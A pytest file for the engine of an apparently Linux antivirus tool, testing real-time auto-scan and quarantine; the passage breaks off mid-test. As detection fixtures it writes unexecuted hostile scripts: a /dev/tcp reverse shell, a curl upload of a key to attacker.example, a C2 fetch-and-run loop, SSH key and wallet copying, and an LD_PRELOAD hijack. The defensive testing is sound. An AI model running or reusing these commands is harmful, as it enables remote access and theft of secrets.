"""
tests/test_engine.py
=====================
Testes do EKEngine (core).
"""

from __future__ import annotations

import asyncio
import os
from pathlib import Path

import pytest

from ekprotection.config.manager import ConfigManager
from ekprotection.core.engine import EKEngine, EngineState


@pytest.fixture
def cfg(tmp_path: Path) -> ConfigManager:
    # Sem config o motor usa os caminhos padrão (/home, /tmp, /usr/bin...):
    # cada start() do teste vigiava a máquina inteira, era lento e qualquer
    # arquivo escrito por outro processo em /home caía no scan_file
    # monkeypatchado (falha intermitente vista em 07/12). Só uma pasta própria.
    watch = tmp_path / "watch"
    watch.mkdir()
    cp = tmp_path / "config.yaml"
    cp.write_text(f"monitor:\n  paths:\n    - {watch}\n")
    os.chmod(cp, 0o600)
    manager = ConfigManager(cp)
    manager.load()
    return manager


class TestEngineState:
    def test_initial_state_is_stopped(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        assert engine.state == EngineState.STOPPED

    def test_is_running_false_initially(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        assert engine.is_running is False

    def test_status_returns_dict(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        status = engine.status()
        assert isinstance(status, dict)
        assert "state" in status
        assert "pid" in status
        assert "version" in status

    @pytest.mark.asyncio
    async def test_start_changes_state(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        await engine.start()
        assert engine.state == EngineState.RUNNING
        await engine.stop()

    @pytest.mark.asyncio
    async def test_stop_changes_state(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        await engine.start()
        await engine.stop()
        assert engine.state == EngineState.STOPPED

    @pytest.mark.asyncio
    async def test_double_start_raises(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        await engine.start()
        with pytest.raises(RuntimeError):
            await engine.start()
        await engine.stop()

    def test_register_subsystem(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        mock_subsystem = object()
        engine.register("test_module", mock_subsystem)
        assert engine.get_subsystem("test_module") is mock_subsystem

    def test_get_missing_subsystem_returns_none(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        assert engine.get_subsystem("nonexistent") is None


class TestAutoScanWiring:
    """Monitor -> scanner: executáveis novos são escaneados sem scan manual."""

    @pytest.fixture(autouse=True)
    def _isolated_data_dir(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        # scanner/quarantine/exceptions/logs só abrem de verdade (sem sudo)
        # com EKP_DATA_DIR setado — sem isso caem em /var/lib/ek-protection
        # (root-owned) e o subsistema fica None.
        monkeypatch.setenv("EKP_DATA_DIR", str(tmp_path / "data"))

    @pytest.mark.asyncio
    async def test_callback_registered_by_default(self, cfg: ConfigManager) -> None:
        engine = EKEngine(cfg)
        await engine.start()
        try:
            assert engine._on_monitor_event_auto_scan_bg in engine.monitor._callbacks
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_created_executable_triggers_scan_file(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from ekprotection.monitor.events import FileEvent, FileEventKind

        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file", lambda p: calls.append(str(p)))

            target = str(tmp_path / "dropped.sh")
            event = FileEvent(kind=FileEventKind.CREATED, path=target)
            await engine._on_monitor_event_auto_scan(event)

            assert calls == [target]
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_non_executable_extension_is_skipped(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from ekprotection.monitor.events import FileEvent, FileEventKind

        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file", lambda p: calls.append(str(p)))

            event = FileEvent(kind=FileEventKind.CREATED, path=str(tmp_path / "photo.jpg"))
            await engine._on_monitor_event_auto_scan(event)

            assert calls == []
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_deleted_and_modified_are_ignored(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from ekprotection.monitor.events import FileEvent, FileEventKind

        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file", lambda p: calls.append(str(p)))

            target = str(tmp_path / "app.bin")
            for kind in (FileEventKind.DELETED, FileEventKind.MODIFIED):
                await engine._on_monitor_event_auto_scan(FileEvent(kind=kind, path=target))

            assert calls == []
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_directory_events_are_skipped(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from ekprotection.monitor.events import FileEvent, FileEventKind

        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file", lambda p: calls.append(str(p)))

            event = FileEvent(kind=FileEventKind.CREATED, path=str(tmp_path / "somedir"), is_dir=True)
            await engine._on_monitor_event_auto_scan(event)

            assert calls == []
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_disabled_via_config_never_registers_callback(
        self, tmp_path: Path
    ) -> None:
        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.auto_scan_new_executables", False)

        engine = EKEngine(manager)
        await engine.start()
        try:
            assert engine._on_monitor_event_auto_scan_bg not in engine.monitor._callbacks
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_created_config_scanned_only_with_config_rules(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Rodada 2026-10-23: config.json (onde o xmrig guarda carteira e
        pool) nunca era auto-escaneado. Agora entra, só com H024."""
        from ekprotection.heuristics.rules import CONFIG_AUTOSCAN_RULES
        from ekprotection.monitor.events import FileEvent, FileEventKind

        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[tuple] = []
            monkeypatch.setattr(engine.scanner, "scan_file",
                                lambda p, heuristic_rules=None: calls.append((str(p), heuristic_rules)))

            for name in ("config.json", "pool.yaml", "miner.conf"):
                for kind in (FileEventKind.CREATED, FileEventKind.MOVED):
                    await engine._on_monitor_event_auto_scan(
                        FileEvent(kind=kind, path=str(tmp_path / name)))
            await engine._on_monitor_event_auto_scan(
                FileEvent(kind=FileEventKind.CREATED, path=str(tmp_path / "run.sh")))

            # O monitor real do engine também vigia /tmp: evento de outro
            # processo ali chamava o mesmo scan_file monkeypatchado.
            calls = [c for c in calls if c[0].startswith(str(tmp_path))]
            assert len(calls) == 7
            assert all(r == CONFIG_AUTOSCAN_RULES for _, r in calls[:6])
            assert calls[6] == (str(tmp_path / "run.sh"), None)
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_config_autoscan_disabled_via_config(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from ekprotection.monitor.events import FileEvent, FileEventKind

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.auto_scan_configs", False)
        engine = EKEngine(manager)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file",
                                lambda p, heuristic_rules=None: calls.append(str(p)))
            await engine._on_monitor_event_auto_scan(
                FileEvent(kind=FileEventKind.CREATED, path=str(tmp_path / "config.json")))
            assert calls == []
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_xmrig_config_json_auto_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso (rodada 2026-10-23): dropa um config.json no
        formato do xmrig (endereço público do General Fund do Monero, pool
        .invalid, nada executa) num diretório monitorado de verdade e
        espera inotify -> auto-scan (só H024) -> quarentena. Um config
        legítimo com "privateKey"/"mnemonic" e endereço ETH (o ruído medido
        nos configs reais da VPS) é dropado antes e não pode gerar nada."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            benign = watched / "hardhat.config.json"
            benign.write_bytes(
                b'{"address": "0x52908400098527886E0F7030069857D2E4169EE7", '
                b'"privateKey": "<redacted>", "mnemonic": "<redacted>"}'
            )
            evil = watched / "config.json"
            evil.write_bytes(
                b'{"donate-level": 1, "pools": [{"algo": "rx/0", '
                b'"url": "stratum+tcp://pool.example.invalid:3333", "user": '
                b'"44AFFq5kSiGBoZ4NMDwYtN18obc8AemS33DBLWs3H7otXft3XjrpDtQGv7SqSsaBYB'
                b'b98uNbr2VBBEt7f2wfn3RVGQBEP3A"}]}'
            )

            match = None
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None and not evil.exists():
                    break

            assert match is not None, "auto-scan não detectou o config.json do xmrig"
            assert match.level.value == "CRITICAL"
            assert not evil.exists()
            assert any(e.original_path == str(evil) for e in engine.quarantine.list_active())
            assert benign.exists()
            assert not any(e.file_path == str(benign) for e in entries)
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_elf_disguised_as_png_and_json_scanned(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso (rodada 2026-10-26): cópia de /bin/true (inofensivo)
        como `update.png` e `x.json`. Antes o .png nunca chegava ao scan (a
        extensão não é executável, e o scanner ainda pulava .png) e o .json
        era escaneado só com H024, então o H022 (disfarce) nunca rodava em
        tempo real."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])

        engine = EKEngine(manager)
        await engine.start()
        try:
            elf = Path("/bin/true").read_bytes()
            png = watched / "update.png"
            png.write_bytes(elf)
            jsn = watched / "x.json"
            jsn.write_bytes(elf)
            real_png = watched / "logo.png"
            real_png.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 64)

            seen: set[str] = set()
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                seen = {e.file_path for e in entries}
                if {str(png), str(jsn)} <= seen:
                    break

            assert str(png) in seen, "ELF disfarçado de .png não foi escaneado em tempo real"
            assert str(jsn) in seen, "ELF disfarçado de .json não foi escaneado em tempo real"
            assert str(real_png) not in seen
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_slow_write_scanned_after_close(
        self, tmp_path: Path
    ) -> None:
        """2026-10-26: o auto-scan rodava no IN_CREATE, com o arquivo pela
        metade (medido: download em 4 partes escaneado com 6735 de 26936
        bytes). Script com o reverse shell só no último pedaço, como chega
        de um `curl -o` lento: tem que ser pego no IN_CLOSE_WRITE."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "update.sh"
            with open(evil, "wb") as f:
                f.write(b"#!/bin/bash\n" + b"# padding\n" * 50)
                f.flush()
                await asyncio.sleep(0.5)  # o CREATED já foi escaneado aqui
                f.write(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")

            match = None
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None:
                    break

            assert match is not None, "conteúdo escrito depois do IN_CREATE não foi escaneado"
            assert match.level.value == "CRITICAL"
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_modified_rescans_only_on_new_exec_bit(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """2026-10-27: `chmod +x` depois da escrita chega como MODIFIED
        (IN_ATTRIB) e era ignorado. Re-scan só na transição sem->com bit de
        um arquivo já escaneado; escrita (MODIFIED sem mudar o bit), arquivo
        nunca escaneado e segundo chmod continuam sem scan."""
        from ekprotection.monitor.events import FileEvent, FileEventKind

        # Monitor real olhando outro lugar: senão o inotify de verdade sobre
        # tmp_path (/tmp) também chama o callback e duplica as chamadas.
        (tmp_path / "unwatched").mkdir()
        cfg.set("monitor.paths", [str(tmp_path / "unwatched")])
        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file", lambda p: calls.append(str(p)))

            payload = tmp_path / "payload"
            payload.write_bytes(b"#!/bin/sh\ntrue\n")
            payload.chmod(0o644)
            never = tmp_path / "never_scanned.sh"
            never.write_bytes(b"#!/bin/sh\n")
            mod = lambda p: FileEvent(kind=FileEventKind.MODIFIED, path=str(p))

            await engine._on_monitor_event_auto_scan(
                FileEvent(kind=FileEventKind.CLOSED, path=str(payload)))
            assert calls == [str(payload)]

            await engine._on_monitor_event_auto_scan(mod(payload))  # escrita, sem bit
            assert calls == [str(payload)]

            payload.chmod(0o755)
            await engine._on_monitor_event_auto_scan(mod(payload))
            assert calls == [str(payload)] * 2

            payload.chmod(0o700)
            await engine._on_monitor_event_auto_scan(mod(payload))
            assert calls == [str(payload)] * 2

            never.chmod(0o755)
            await engine._on_monitor_event_auto_scan(mod(never))
            assert calls == [str(payload)] * 2
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_modified_after_replace_is_not_treated_as_chmod(
        self, cfg: ConfigManager, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """Inode diferente = outro arquivo no mesmo path; esse caminho é
        coberto pelo CREATED/MOVED dele, não pelo re-scan de chmod."""
        from ekprotection.monitor.events import FileEvent, FileEventKind

        # Monitor real olhando outro lugar: senão o inotify de verdade sobre
        # tmp_path (/tmp) também chama o callback e duplica as chamadas.
        (tmp_path / "unwatched").mkdir()
        cfg.set("monitor.paths", [str(tmp_path / "unwatched")])
        engine = EKEngine(cfg)
        await engine.start()
        try:
            calls: list[str] = []
            monkeypatch.setattr(engine.scanner, "scan_file", lambda p: calls.append(str(p)))

            target = tmp_path / "run.sh"
            target.write_bytes(b"#!/bin/sh\n")
            target.chmod(0o644)
            await engine._on_monitor_event_auto_scan(
                FileEvent(kind=FileEventKind.CLOSED, path=str(target)))
            other = tmp_path / "other.sh"
            other.write_bytes(b"#!/bin/sh\n")
            other.chmod(0o755)
            os.replace(other, target)  # inode diferente (unlink+create pode reusar)
            await engine._on_monitor_event_auto_scan(
                FileEvent(kind=FileEventKind.MODIFIED, path=str(target)))
            assert calls == [str(target)]
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_chmod_x_after_write_triggers_h021(
        self, staging_tmp_path: Path
    ) -> None:
        """Teste intenso 2026-10-27: script inofensivo escrito sem bit de
        exec em diretório oculto de área temporária (`.X25-unix/.rsync/c/tsm`,
        layout de dropper de minerador) e só depois `chmod +x`, como faz
        `curl -o x && chmod +x x`. O scan do CLOSED via `is_executable=False`
        e o H021 nunca rodava com o bit. (Em /tmp o H002 já pega o script;
        fora de /tmp — `~/.cache/.sshd` — o H021 é a única regra.)"""
        tmp_path = staging_tmp_path  # área temporária sem tocar o /tmp real
        watched = tmp_path / "watch"
        drop = watched / ".X25-unix" / ".rsync" / "c"
        drop.mkdir(parents=True)

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])

        engine = EKEngine(manager)
        await engine.start()
        try:
            fired: list[list[str]] = []
            real_analyze = engine.heuristics.analyze

            def spy(path, *a, **kw):
                res = real_analyze(path, *a, **kw)
                if str(path) == str(tsm):
                    fired.append(list(res.rules_fired))
                return res

            engine.scanner._heuristics.analyze = spy

            tsm = drop / "tsm"
            tsm.write_bytes(b"#!/bin/sh\necho ok\n")
            tsm.chmod(0o644)
            for _ in range(50):
                await asyncio.sleep(0.1)
                if fired:
                    break
            assert fired and all("H021" not in f for f in fired)
            tsm.chmod(0o755)

            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                if any("H021" in f for f in fired):
                    break

            assert any("H021" in f for f in fired), (
                f"chmod +x depois da escrita não gerou re-scan com H021: {fired}")
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_real_eicar_via_fs_watcher(
        self, tmp_path: Path
    ) -> None:
        """Dropa o EICAR real num path monitorado e espera o auto-scan
        detectar via inotify de verdade, sem chamar scan_file manualmente."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])

        engine = EKEngine(manager)
        await engine.start()
        try:
            eicar = watched / "eicar_test.sh"
            eicar.write_bytes(
                b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
            )

            detected = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                if any(e.file_path == str(eicar) for e in entries):
                    detected = True
                    break

            assert detected, "auto-scan não detectou o EICAR via monitor em tempo real"
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_simulated_reverse_shell_auto_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária):
        dropa um script com um reverse shell literal (inofensivo — nunca
        executado, só o padrão de texto que um invasor real usaria) num
        diretório monitorado de verdade e espera o pipeline completo —
        inotify real -> auto-scan -> HeuristicEngine -> auto-quarentena —
        reagir sozinho, sem nenhuma chamada manual a scan_file/quarantine.

        Cobre o achado desta rodada (03:00 2026-08-29): antes do fix em
        `HeuristicEngine._calculate_score` (piso de severidade) e em
        `ScanEngine._scan_file_inner` (heurística "crítico" agora vira
        THREAT), este cenário nunca era quarentenado automaticamente —
        ficava só como SUSPICIOUS/"baixo" no log, mesmo sendo um indicador
        inequívoco de reverse shell."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "update.sh"
            evil.write_bytes(
                b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
            )

            quarantined = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None and not evil.exists():
                    quarantined = True
                    break

            assert quarantined, (
                "auto-scan detectou mas não quarentenou automaticamente o "
                "reverse shell simulado via monitor em tempo real"
            )
            assert match.level.value == "CRITICAL"

            active = engine.quarantine.list_active()
            assert any(e.original_path == str(evil) for e in active)
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_crypto_wallet_string_detected_not_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-04): dropa um script tipo dropper de cryptominer (config
        com endereço de carteira de payout, regra H018 — "Strings de
        Wallet Crypto", a regra mais diretamente ligada ao foco de proteção
        de criptoativos desta tarefa) num diretório monitorado de verdade.

        H018 é severidade "alto" (não "crítico") — diferente do reverse
        shell (08-29), o piso de severidade não deve elevar isso a
        "crítico" sozinho, então o comportamento correto é: detectado e
        logado como SUSPICIOUS, mas SEM auto-quarentena (arquivo continua
        no disco pra revisão manual). Nunca tinha sido validado via
        pipeline real (monitor->auto-scan->heurística) antes desta rodada
        — só via HeuristicContext construído manualmente em
        tests/test_heuristics.py::TestRuleH018CryptoStrings."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            # Rodada 2026-10-22: o endereço tinha 38 dígitos hex (não é
            # ETH), então o H018 nunca disparou aqui — quem passava o teste
            # era o H002 (tmp_path fica em /tmp). Corrigido pra 40 dígitos;
            # o H002 continua disparando junto, o isolamento do H018 fica
            # nos testes unitários (TestRuleH018ChecksumAndBoundary).
            evil = watched / "xmrig-update.sh"
            evil.write_bytes(
                b"#!/bin/bash\n"
                b"WALLET=0x000000000000000000000000000000000000dEaD\n"
                b"echo starting miner with wallet $WALLET\n"
            )

            match = None
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None:
                    break

            assert match is not None, (
                "auto-scan não detectou a string de wallet crypto via "
                "monitor em tempo real"
            )
            assert match.level.value == "WARNING"
            assert evil.exists(), (
                "severidade 'alto' isolada não deveria disparar auto-quarentena"
            )
            assert not any(
                e.original_path == str(evil) for e in engine.quarantine.list_active()
            )
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_local_wallet_credential_access_detected_not_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-17): achado real ao revisar H009/H023 — um script que só
        *lê/copia localmente* uma credencial/wallet (sem nenhum primitivo de
        rede no mesmo arquivo) não disparava nenhuma das 23 regras: H009
        só olhava /etc/shadow&cia (credenciais de SO), e H023 (exfiltração)
        exige o combo com curl/wget. Um stager/coletor que só junta os
        arquivos num diretório pra retirada manual/2ª etapa passava batido.

        H009 é severidade "alto" (mesmo piso de H018) — comportamento
        esperado é detectar e logar como SUSPICIOUS, sem auto-quarentena
        (H023 continua sendo o caminho "crítico" quando o upload de rede
        está presente no mesmo arquivo)."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "collect.sh"
            evil.write_bytes(
                b"#!/bin/bash\n"
                b"mkdir -p /tmp/.cache-x\n"
                b"cp ~/.ethereum/keystore/* /tmp/.cache-x/\n"
                b"cp ~/.ssh/id_rsa /tmp/.cache-x/\n"
            )

            match = None
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None:
                    break

            assert match is not None, (
                "auto-scan não detectou o acesso local a credencial/wallet "
                "via monitor em tempo real"
            )
            assert match.level.value == "WARNING"
            assert evil.exists(), (
                "severidade 'alto' isolada não deveria disparar auto-quarentena"
            )
            assert not any(
                e.original_path == str(evil) for e in engine.quarantine.list_active()
            )
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_secret_exfiltration_auto_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-15): dropa um script que lê a própria chave do vault de
        quarentena e a envia pra um host externo via curl -F (padrão de
        exfiltração real, nunca executado de verdade) num diretório
        monitorado real.

        Achado desta rodada: nenhuma regra existente cobria esse padrão —
        H009 ("Acesso a Arquivos Sensíveis") só olha /etc/shadow&cia
        (credenciais do SO), não segredos do próprio EK-Protection nem de
        wallet; H019 ("Beacon C2") exige loop sleep+curl, não upload
        único. Nova regra H023 ("Exfiltração de Segredo/Wallet",
        severidade "crítico") fecha o gap — combinação de path sensível
        (quarantine.key/auth.hash/wallet.dat/keystore/id_rsa/mnemonic) +
        upload de rede (curl -d/-F/-T, wget --post-data)."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "backup-helper.sh"
            evil.write_bytes(
                b"#!/bin/bash\n"
                b"curl -F 'f=@/home/user/.config/ekprotection/quarantine.key' "
                b"http://attacker.example/exfil\n"
            )

            quarantined = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None and not evil.exists():
                    quarantined = True
                    break

            assert quarantined, (
                "auto-scan detectou mas não quarentenou automaticamente a "
                "exfiltração de segredo simulada via monitor em tempo real"
            )
            assert match.level.value == "CRITICAL"

            active = engine.quarantine.list_active()
            assert any(e.original_path == str(evil) for e in active)
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_c2_beacon_request_then_sleep_auto_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-16): dropa um script de beacon C2 clássico — check-in via
        rede, depois dorme, em loop — num diretório monitorado de verdade.

        Achado desta rodada: a regra H019 só casava a ordem "sleep antes
        de curl/wget/nc" (`ekprotection/heuristics/rules.py`); o padrão
        real mais comum de beacon (faz a requisição de check-in, DEPOIS
        dorme, repete) nunca era detectado — um invasor com esse loop
        passava batido pelas 23 regras. Corrigido pra checar sleep e
        rede de forma independente de ordem. Achado secundário no mesmo
        regex: `nc` sem word-boundary batia como substring de palavras
        comuns (function/sync/balance/announce), gerando falso-positivo
        crítico (auto-quarentena) em script benigno com sleep + qualquer
        uma dessas palavras — coberto em
        tests/test_heuristics.py::TestRuleH019C2Beacon (unit, não
        precisa do pipeline real pra provar ausência de falso-positivo)."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "healthcheck.sh"
            evil.write_bytes(
                b"#!/bin/bash\n"
                b"while true; do\n"
                b"  curl -s http://c2.evil.example/cmd -o /tmp/.c\n"
                b"  sh /tmp/.c\n"
                b"  sleep 60\n"
                b"done\n"
            )

            quarantined = False
            for _ in range(50):  # até ~5s
                await asyncio.sleep(0.1)
                entries = engine.logs.query(QueryFilter(event_type=EventType.SCAN_MATCH))
                match = next((e for e in entries if e.file_path == str(evil)), None)
                if match is not None and not evil.exists():
                    quarantined = True
                    break

            assert quarantined, (
                "auto-scan detectou mas não quarentenou automaticamente o "
                "beacon C2 (request-then-sleep) via monitor em tempo real"
            )
            assert match.level.value == "CRITICAL"

            active = engine.quarantine.list_active()
            assert any(e.original_path == str(evil) for e in active)
        finally:
            await engine.stop()

    @pytest.mark.asyncio
    async def test_end_to_end_ld_preload_shell_hijack_auto_quarantined(
        self, tmp_path: Path
    ) -> None:
        """Teste intenso de invasão simulada (checklist da tarefa diária,
        2026-09-18): dropa um script shell que seta LD_PRELOAD pra
        sequestrar as libs de um processo alvo (ex.: wallet CLI, bot da
        Exchange) num diretório monitorado de verdade.

        Achado desta rodada: H014 ("ptrace / LD_PRELOAD") exigia
        `is_elf=True` pra QUALQUER sinal, inclusive LD_PRELOAD — mas
        LD_PRELOAD é técnica de env var/config, não syscall nativa, o
        vetor real mais comum é justamente um dropper em shell (não um
        binário compilado) setando a variável antes de lançar o alvo, ou
        escrevendo direto em /etc/ld.so.preload pra sequestro persistente
        de todo processo do sistema. Esse script passava batido pelas 23
        regras antes do fix. Corrigido separando os 2 sinais: ptrace()
        continua exigindo ELF (é syscall nativa, sem sentido em script),
        LD_PRELOAD/ld.so.preload agora dispara em ELF OU script."""
        from ekprotection.logs.models import EventType, QueryFilter

        watched = tmp_path / "watch"
        watched.mkdir()

        manager = ConfigManager(tmp_path / "config.yaml")
        manager.load()
        manager.set("monitor.paths", [str(tmp_path)])  # não a máquina toda (07/12)
        manager.set("monitor.paths", [str(watched)])
        manager.set("quarantine.auto_quarantine_critical", True)

        engine = EKEngine(manager)
        await engine.start()
        try:
            evil = watched / "launcher.sh"
            evil.write_bytes(
                b"#!/bin/bash\n"
                b"export LD_PRELOAD=/tmp/.hook.so\n"
                b"exec /usr/local/bin/wallet-cli \"$@\"\n"
            )

